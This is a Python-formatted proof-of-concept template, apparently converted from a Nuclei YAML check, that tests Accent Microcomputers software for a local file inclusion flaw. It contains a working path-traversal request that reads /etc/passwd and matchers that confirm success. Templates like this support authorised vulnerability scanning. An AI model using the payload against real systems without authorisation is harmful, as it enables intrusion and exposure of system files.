# -*- coding: utf-8 -*-
# POC: Accent Microcomputers LFI  [severity: high]
# 源文件: accent-microcomputers-lfi-17.yaml  (由 poc2py.py 从 YAML 精确转换, 1:1 镜像)
# Python 脚本 POC: vuln5.py 加载器 exec 后提取模块级 POC 字典, 语义与 YAML 完全一致
# 5 要素: info(名称/等级) / http[].method|path(目标) / payloads(载荷) /
#          http[].matchers(状态码/返回信息) / extractors(指纹提取)
POC = {'id': 'accent-microcomputers-lfi',
 'info': {'name': 'Accent Microcomputers LFI',
          'author': '0x_Akoko',
          'severity': 'high',
          'description': 'A local file inclusion vulnerability in Accent Microcomputers offerings '
                         'could allow remote attackers to retrieve password files.',
          'reference': ['https://cxsecurity.com/issue/WLB-2018050036', 'http://www.accent.com.pl'],
          'tags': 'microcomputers,accent,lfi',
          'classification': {'cvss-metrics': 'CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N',
                             'cvss-score': 8.6,
                             'cve-id': None,
                             'cwe-id': 'CWE-22'}},
 'requests': [{'method': 'GET',
               'path': ['{{BaseURL}}/index.php?id=50&file=../../../../../../../../../etc/passwd'],
               'matchers-condition': 'and',
               'matchers': [{'type': 'regex', 'regex': ['root:[x*]:0:0']},
                            {'type': 'status', 'status': [200]}]}]}
